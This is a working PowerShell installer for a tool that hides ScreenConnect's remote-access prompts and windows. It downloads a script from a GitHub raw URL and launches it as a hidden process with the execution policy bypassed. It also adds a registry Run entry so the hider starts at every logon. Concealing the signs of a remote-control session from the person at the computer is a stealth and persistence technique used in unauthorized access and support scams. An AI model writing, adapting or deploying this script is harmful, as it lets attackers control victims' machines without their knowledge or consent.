# One-shot client install: download hider, start it, run at logon (no extra files needed beside this script or RUN-ME.cmd)
$ErrorActionPreference = 'Stop'

$installDir = Join-Path $env:LOCALAPPDATA 'hide'
$scriptPath = Join-Path $installDir 'hide-sc.ps1'
$launcher   = Join-Path $installDir 'hide-run.cmd'
$log        = Join-Path $env:TEMP 'hide-install.log'
$githubRaw  = 'https://raw.githubusercontent.com/chanelwolthuis-del/hidezip/main'

function Log([string]$m) {
    "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') $m" | Out-File -FilePath $log -Append -Encoding ascii
}

function Download([string]$url, [string]$dest) {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    $curl = Join-Path $env:SystemRoot 'System32\curl.exe'
    if (Test-Path -Path $curl) {
        & $curl -fsSL -o $dest $url
        return
    }
    Invoke-WebRequest -Uri $url -OutFile $dest -UseBasicParsing
}

try {
  if (Test-Path -Path $log) { Remove-Item -Path $log -Force }
  Log 'client-install started'
  New-Item -ItemType Directory -Path $installDir -Force | Out-Null

  $localHider = Join-Path $PSScriptRoot 'hide-sc.ps1'
  if (Test-Path -Path $localHider) {
    Write-Host '[1/3] Copy hide-sc.ps1 from script folder...'
    Copy-Item -Path $localHider -Destination $scriptPath -Force
    Log "copied local hide-sc.ps1"
  }
  else {
    Write-Host '[1/3] Download hide-sc.ps1...'
    Download ($githubRaw + '/hide-sc.ps1') $scriptPath
    Log 'downloaded hide-sc.ps1'
  }

  if (-not (Test-Path -Path $scriptPath)) { throw 'hide-sc.ps1 missing' }

  $launcherBody = "@echo off`r`nstart `"`" /B `"%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe`" -NoProfile -STA -WindowStyle Hidden -ExecutionPolicy Bypass -File `"%~dp0hide-sc.ps1`"`r`nexit /b 0`r`n"
  Set-Content -Path $launcher -Value $launcherBody -Encoding ASCII

  Write-Host '[2/3] Install folder:' $installDir

  Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue |
    Where-Object { $_.CommandLine -like '*hide-sc.ps1*' } |
    ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }

  Write-Host '[3/3] Starting hider (ScreenConnect prompt/windows)...'
  Start-Process -FilePath $launcher -WindowStyle Hidden
  Start-Sleep -Seconds 2

  $hider = Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue |
    Where-Object { $_.CommandLine -like '*hide-sc.ps1*' }
  if (-not $hider) {
    throw 'Hider did not start. Check ExecutionPolicy or antivirus.'
  }

  $sc = Get-CimInstance Win32_Process -ErrorAction SilentlyContinue |
    Where-Object { $_.Name -like 'ScreenConnect*' } |
    Select-Object -First 1
  if (-not $sc) {
    Write-Host 'Note: No ScreenConnect process yet (connect first or open client).'
    Log 'no ScreenConnect process at install time'
  }
  else {
    Log ('ScreenConnect running: ' + $sc.Name + ' pid=' + $sc.ProcessId)
  }

  $runVal = "`"$launcher`""
  Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'HideScreenConnectUI' -Value $runVal -Force

  Log 'success'
  Write-Host 'Done. If prompt still shows, check' (Join-Path $env:TEMP 'sc_hide_run.log')
  exit 0
}
catch {
  Log "ERROR $($_.Exception.Message)"
  Write-Host "FAILED: $($_.Exception.Message)"
  exit 1
}